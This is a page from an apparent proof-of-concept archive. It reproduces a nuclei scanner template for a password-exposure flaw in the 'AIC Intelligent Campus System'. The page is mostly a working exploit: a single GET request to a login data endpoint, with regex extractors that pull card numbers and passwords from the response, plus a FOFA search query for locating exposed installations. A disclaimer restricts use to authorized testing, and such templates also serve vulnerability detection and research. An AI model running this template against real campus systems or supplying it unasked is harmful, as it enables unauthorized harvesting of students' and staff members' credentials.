---
title: 'aic-intelligent-password-exposure: AIC Intelligent Campus System - Password Exposure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: AIC Intelligent Campus System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/aic-intelligent-password-exposure.yaml
biupoc_url: https://poc.biu.life/ti/JU4YK-Ykqql_65x9W9UjB2-Us38AkZurg4Yol9lxusu5s1CneeuXhFAjgLyAhrekvHJ3djt6lWNx2-GsLGTk6fyJtXgTX7t0UoWsP8qRtdh7lTkzTPSGCGdA
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/emadshanab/goby-poc/blob/main/AIC-Intelligent-Campus-System-Password-Leak.json
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
---

# aic-intelligent-password-exposure: AIC Intelligent Campus System - Password Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JU4YK-Ykqql_65x9W9UjB2-Us38AkZurg4Yol9lxusu5s1CneeuXhFAjgLyAhrekvHJ3djt6lWNx2-GsLGTk6fyJtXgTX7t0UoWsP8qRtdh7lTkzTPSGCGdA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：AIC Intelligent Campus System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Due to the design logic defects, the super password is leaked, which can kill more than 40 campus systems.<br>

## PoC

```yaml
id: aic-intelligent-password-exposure

info:
  name: AIC Intelligent Campus System - Password Exposure
  author: SleepingBag945
  severity: medium
  description: |
    Due to the design logic defects, the super password is leaked, which can kill more than 40 campus systems.<br>
  metadata:
    max-request: 1
    fofa-query: title="AIC智能校园系统"
  tags: aic,exposure,password,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/datacenter/dataOrigin.ashx?c=login"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 && contains(body_1,"卡号\":\"") && contains(body_1,"密码\":\"")'
        condition: and

    extractors:
      - type: regex
        name: username
        part: body
        group: 1
        regex:
          - "\"卡号\":\"(.*?)\""

      - type: regex
        name: passwd
        part: body
        group: 1
        regex:
          - "\"密码\":\"(.*?)\""
# digest: 4a0a0047304502203f3cd795a75383eeecfeddb7aca5957e26530c7eb150011316688e039bf69e0302210084dcf05204fa569987e99875a9aec0b6ea02195abd4236bab9458000d567175d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aic-intelligent-password-exposure-aic-intelligent-campus-system-password-exposure.yaml`](../../pocs/2025/2025_aic-intelligent-password-exposure-aic-intelligent-campus-system-password-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/aic-intelligent-password-exposure.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/emadshanab/goby-poc/blob/main/AIC-Intelligent-Campus-System-Password-Leak.json
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
